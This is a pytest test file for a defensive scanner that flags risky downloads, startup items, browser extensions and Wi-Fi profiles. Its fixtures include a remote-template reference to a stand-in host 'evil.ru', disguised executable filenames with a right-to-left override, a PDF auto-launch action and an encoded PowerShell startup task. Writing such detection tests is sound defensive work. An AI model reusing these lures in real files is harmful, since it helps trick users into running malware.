"""Downloads, startup items, browser extensions and saved Wi-Fi networks."""

import hashlib
import io
import json
import zipfile

import pytest

from redscan.opsec import download, extensions, startup, wifi


def names(name: str, data: bytes) -> list[tuple[str, str]]:
    return [(check.state, check.name) for check in download.look(name, io.BytesIO(data))
            if check.state in ("bad", "look")]


def zipped(**files: bytes) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as archive:
        for name, body in files.items():
            archive.writestr(name, body)
    return out.getvalue()


TEMPLATE = (b'<Relationship Type="http://x/attachedTemplate" Target="http://evil.ru/a.dotm" '
            b'TargetMode="External"/>')


@pytest.mark.parametrize("name, data, found", [
    ("a.pdf", b"%PDF-1.4", []), ("setup.exe", b"MZ", []), ("a.docx", zipped(**{"word/x": b""}), []),
    ("a.txt", b"MZ is how it starts", [("bad", "Contents")]),
    ("photo.jpg", b"MZ\x90", [("bad", "Contents")]),
    ("a.pdf", b"L\0\0\0\x01\x14\x02\0", [("bad", "Contents")]),
    ("a.pdf", b"\x89PNG", [("look", "Contents")]),
    ("invoice.pdf.exe", b"MZ", [("bad", "Name")]), ("a.pdf   .scr", b"MZ", [("bad", "Name")]),
    ("ann\u202efdp.exe", b"MZ", [("bad", "Name")]), ("report.v2.exe", b"MZ", []),
    ("a.docm", zipped(**{"word/vbaProject.bin": b""}), [("look", "Macros")]),
    ("a.doc", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + "_VBA_PROJECT".encode("utf-16-le"),
     [("look", "Macros")]),
    ("a.docx", zipped(**{"word/_rels/settings.xml.rels": TEMPLATE}), [("bad", "Template")]),
    ("a.pdf", b"%PDF-1.4 /OpenAction <</S /Launch>>", [("look", "PDF")]),
    ("a.zip", zipped(**{"cat.jpg.exe": b"MZ"}), [("bad", "Name"), ("look", "Archive")]),
    ("a.zip", zipped(**{"cat.jpg": b""}), []),
    ("a.zip", b"PK\x03\x04broken", [("look", "Archive")]),
])
def test_a_download_is_judged_by_its_name_and_contents(name, data, found):
    assert names(name, data) == found


def test_a_checksum_and_a_signature_are_compared(tmp_path, monkeypatch):
    path = tmp_path / "setup.exe"
    path.write_bytes(b"MZ")
    monkeypatch.setattr(download, "on_windows", lambda: True)
    said = {}
    monkeypatch.setattr(download, "signatures", lambda paths: {paths[0]: said["now"]})

    def state(name, status="Valid", expected=None):
        said["now"] = (status, "Acme")
        return {check.name: check.state for check in download.inspect_file(path, expected)}[name]

    assert state("Checksum", expected=hashlib.sha256(b"MZ").hexdigest().upper()) == "ok"
    assert state("Checksum", expected="0" * 64) == "bad"
    for status, verdict in (("Valid", "ok"), ("HashMismatch", "bad"), ("NotSigned", "look"),
                            ("NotTrusted", "look")):
        assert state("Signature", status) == verdict


def test_a_file_the_antivirus_blocks_is_told_as_that(tmp_path, monkeypatch):
    path = tmp_path / "a.zip"
    path.write_bytes(b"PK")

    def blocked(*args):
        raise OSError(22, "Invalid argument")

    monkeypatch.setattr(download, "on_windows", lambda: True)
    monkeypatch.setattr(type(path), "open", blocked)
    assert [check.name for check in download.inspect_file(path)] == ["Antivirus"]
    with pytest.raises(OSError):
        download.inspect_file(tmp_path / "gone.zip")


@pytest.mark.parametrize("command, path", [
    (r'"C:\Program Files\A\a.exe" --quiet', r"C:\Program Files\A\a.exe"),
    (r"C:\Program Files\A\a.exe -k x", r"C:\Program Files\A\a.exe"),
    (r"C:\a.exe.d\b.exe", r"C:\a.exe.d\b.exe"), (r"\??\C:\a.exe", r"C:\a.exe"),
    (r"\SystemRoot\x\a.exe", r"C:\W\x\a.exe"), (r"system32\a.exe", r"C:\W\system32\a.exe"),
    ("notepad", "notepad"),
])
def test_the_program_is_found_in_a_command_line(monkeypatch, command, path):
    monkeypatch.setenv("SystemRoot", r"C:\W")
    assert startup.program(command) == path


def test_what_starts_by_itself_is_judged_and_what_is_off_is_not():
    def item(name, command, kind="app", off=False):
        return {"name": name, "command": command, "kind": kind, "off": off}

    good, bad, plain = r"C:\Program Files\good.exe", r"C:\bad.exe", r"C:\plain.exe"
    shell = r"C:\W\powershell.exe"
    signed = {good: ("Valid", "Acme"), bad: ("HashMismatch", "Acme"), plain: ("NotSigned", ""),
              shell: ("Valid", "Microsoft")}
    checks = startup.judge([
        item("good", f'"{good}"'), item("bad", bad), item("plain", plain),
        item("off", bad, off=True),
        item("gone", r"C:\gone.exe"), item("script", f'"{shell}" -enc AAAA', "task"),
        item("unquoted", good, "service"), item("quoted", f'"{good}"', "service"),
        item("empty", ""),
    ], signed, set(signed))
    assert [(check.state, check.name) for check in checks] == [
        ("bad", "bad (app)"), ("look", "gone (app)"), ("look", "plain (app)"),
        ("look", "script (task)"), ("look", "unquoted (service)"),
        ("ok", "good (app)"), ("ok", "quoted (service)")]
    assert "-enc AAAA" in checks[3].said


def test_extensions_are_judged_by_what_they_are_allowed(tmp_path):
    def entry(name, location=1, off=(), **allowed):
        return {"path": f"id\\{name}", "manifest": {"name": name}, "location": location,
                "disable_reasons": list(off), "active_permissions": allowed}

    folder = tmp_path / "Default"
    named = folder / "Extensions" / "id" / "1.0"
    (named / "_locales" / "en").mkdir(parents=True)
    (named / "manifest.json").write_text('{"name": "__MSG_appName__", "default_locale": "en"}')
    (named / "_locales" / "en" / "messages.json").write_text(
        '{"appname": {"message": "Real Name"}}')
    (folder / "Secure Preferences").write_text(json.dumps({"extensions": {"settings": {
        "a": entry("Reader", explicit_host=["<all_urls>"], api=["cookies", "storage"]),
        "b": entry("OneSite", explicit_host=["https://mail.example.com/*"], api=["storage"]),
        "c": entry("Script", scriptable_host=["*://*/*"]), "d": entry("Off", off=[1]),
        "e": entry("BuiltIn", location=5), "f": entry("Folder", location=4),
        "g": {"path": "id/1.0", "location": 1}, "h": {"disable_reasons": [8192]}}}}))
    checks, off = extensions.look({"Chrome": tmp_path, "Edge": tmp_path / "gone"})
    assert off == 1 and {check.name: (check.state, check.said) for check in checks} == {
        "Reader (Chrome)": ("look", "can read and change every site you visit, read cookies"),
        "OneSite (Chrome)": ("ok", "no far-reaching access"),
        "Script (Chrome)": ("look", "can read and change every site you visit"),
        "Folder (Chrome)": ("look", "loaded from a folder, not a store"),
        "Real Name (Chrome)": ("ok", "no far-reaching access")}


def test_firefoxes_extensions_are_judged_too(tmp_path):
    def addon(name, location="app-profile", active=True, origins=(), permissions=(), **more):
        return {"id": name, "type": "extension", "location": location, "active": active,
                "defaultLocale": {"name": name}, "signedState": 2, "foreignInstall": False,
                "userPermissions": {"permissions": list(permissions), "origins": list(origins)},
                **more}

    (tmp_path / "abc.default-release").mkdir()
    (tmp_path / "abc.default-release" / "extensions.json").write_text(json.dumps({"addons": [
        addon("Blocker", origins=["<all_urls>"], permissions=["proxy", "tabs"]), addon("Small"),
        addon("BuiltIn", "app-builtin-addons", signedState=None), addon("Off", active=False),
        addon("Theme", type="theme"), addon("Unsigned", signedState=0),
        addon("Planted", foreignInstall=True), addon("NoRights", userPermissions=None)]}))
    checks, off = extensions.look({"Firefox": tmp_path})
    assert off == 1 and {check.name: (check.state, check.said) for check in checks} == {
        "Blocker (Firefox)": ("look", "can read and change every site you visit, "
                                      "reroute your traffic"),
        "Small (Firefox)": ("ok", "no far-reaching access"),
        "NoRights (Firefox)": ("ok", "no far-reaching access"),
        "Unsigned (Firefox)": ("look", "not signed by Mozilla"),
        "Planted (Firefox)": ("look", "put there by another program, not by you")}


@pytest.mark.parametrize("lock, cipher, joins, hidden, state", [
    ("WPA3SAE", "AES", "auto", "false", "ok"), ("OWE", "AES", "auto", "false", "ok"),
    ("open", "none", "auto", "false", "fix"), ("open", "none", "manual", "false", "look"),
    ("open", "WEP", "manual", "false", "fix"), ("WPA2PSK", "AES", "auto", "true", "look"),
    ("WPAPSK", "TKIP", "auto", "false", "look"),
])
def test_a_saved_network_is_judged(lock, cipher, joins, hidden, state):
    check = wifi.judge(
        '<?xml version="1.0"?>'
        '<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">'
        "<name>Cafe &amp; Co</name><SSIDConfig><SSID><name>x</name></SSID>"
        f"<nonBroadcast>{hidden}</nonBroadcast></SSIDConfig>"
        f"<connectionMode>{joins}</connectionMode>"
        f"<MSM><security><authEncryption><authentication>{lock}</authentication>"
        f"<encryption>{cipher}</encryption></authEncryption></security></MSM></WLANProfile>")
    assert (check.state, check.name) == (state, "Cafe & Co")
